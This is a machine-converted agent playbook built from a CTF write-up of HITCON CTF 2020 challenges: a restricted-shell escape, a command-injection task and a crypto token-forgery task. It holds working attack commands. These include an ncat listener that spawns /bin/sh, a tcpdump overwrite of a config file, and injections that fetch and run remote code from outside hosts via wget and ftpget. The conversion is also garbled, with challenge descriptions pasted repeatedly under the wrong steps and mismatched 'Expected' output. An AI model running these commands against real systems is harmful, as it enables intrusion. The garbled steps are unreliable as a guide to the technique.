---
id: hitcon-ctf-2020
name: HITCON CTF 2020
description: In this challenge we have a limited sandbox shell. Only a few commands can be run: top, htop, ping, traceroute .... Those commands use busybox binary. The functionality is pretty limited. There is also a command enable requiring password to execute (Cisco switches have this command as well), so the first step is to leak the password. @Billy found htop supports strace on a process. We can strace another sandbox shell process and run enable. strace will leak the password through read() system call. After enable, we have a new command tcpdump. tcpdump -w can write arbitrary files with some limita
category: pwn
triggers: [hitcon ctf 2020, xor, 20201128 hitconctf, hitcon, ctf]
tools: [wget, python, pwntools, file, tcpdump, strace, pycryptodome, z3]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 50
network: true
validation: imported
source_playbook: balsn-ctf-writeup-d475984c0c44
source_type: technique
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HITCON CTF 2020

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `balsn-ctf-writeup-d475984c0c44.json` (`TECH-B6FD8811828AE3BE`)
**Source validation:** `imported`

## When to use

- HITCON CTF 2020
- xor
- 20201128 Hitconctf

## Steps

### 1. oShell

In this challenge we have a limited sandbox shell. Only a few commands can be run: top, htop, ping, traceroute .... Those commands use busybox binary. The functionality is pretty limited. There is also a command enable requiring password to execute (Cisco switches have this command as well), so the first step is to leak the password. @Billy found htop supports strace on a process. We can strace another sandbox shell process and run enable. strace will leak the password through read() system call

```bash
tcpdump -n -i eth0 -w /home/oShell/.toprc -U -A udp port 42345 -vvvv
```

**Expected:** compress_savefile failed. Functionality not implemented under your system ... traceroute -i eth0 -p 42344 -f 12 {target_ip}

### 2. oShell (command 2)

In this challenge we have a limited sandbox shell. Only a few commands can be run: top, htop, ping, traceroute .... Those commands use busybox binary. The functionality is pretty limited. There is also a command enable requiring password to execute (Cisco switches have this command as well), so the first step is to leak the password. @Billy found htop supports strace on a process. We can strace another sandbox shell process and run enable. strace will leak the password through read() system call Documented artifact: ncat -klu 42345 -v --sh-exec "echo -e '\npipe\tx\texec /bin/sh 1>&0 2>&0'"

**Expected:** compress_savefile failed. Functionality not implemented under your system ... traceroute -i eth0 -p 42344 -f 12 {target_ip}

### 3. Baby Shark

Command injection using ;: Flag: <REDACTED_FLAG>

```bash
ls ; wget kaibro.tw
ls ; sh index.html
```

### 4. Solution 1

by @kaibro Command injection using (). Bypass . limitation using decimal ip address. Because wget in busybox cannot specifiy the name without -o, we use ftpget to download the file with a custom filename. Flag: <REDACTED_FLAG>

```bash
ls ()ftpget 921608994:10001 meow123 meow123
ls ()sh meow123
```

### 5. Solutoin 2

by bookgin

```bash
ls ()python3
ls
find =chr(0x5f)+chr(0x5f)+ ...
find
id ,eval(find)
id
```

### 6. another secret note

In this challenge, this key will never change The service given two mainly function : register : Encrypt {'secret': '<REDACTED_FLAG> with any name in ascii character login : 1. Decrypt the token, and you can set the IV if you want. (Note that if you set the IV, The default IV will change. We can use this feature to do something.) 2. Make 'cmd' exists in decrypted token, you can execute given function. get_secret get_time note read_note 3. Encrypted the data again

```python
open('key','rb').read()
```

### 7. another secret note (command 2)

In this challenge, this key will never change The service given two mainly function : register : Encrypt {'secret': '<REDACTED_FLAG> with any name in ascii character login : 1. Decrypt the token, and you can set the IV if you want. (Note that if you set the IV, The default IV will change. We can use this feature to do something.) 2. Make 'cmd' exists in decrypted token, you can execute given function. get_secret get_time note read_note 3. Encrypted the data again

```python
json.loads('{"a":"z","b":"y"}')
# -> {'a': 'z', 'b': 'y'}
json.loads('{"":"a","":"b"}')
# -> {'': 'b'}
```

### 8. another secret note (command 3)

In this challenge, this key will never change The service given two mainly function : register : Encrypt {'secret': '<REDACTED_FLAG> with any name in ascii character login : 1. Decrypt the token, and you can set the IV if you want. (Note that if you set the IV, The default IV will change. We can use this feature to do something.) 2. Make 'cmd' exists in decrypted token, you can execute given function. get_secret get_time note read_note 3. Encrypted the data again

```python
0123456789ABCDEF
{"secret": "hitc` <- First block
{"": 12,  "t": "  <- Set IV to change first block
{"": 12, "t": "o  <- After Login
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
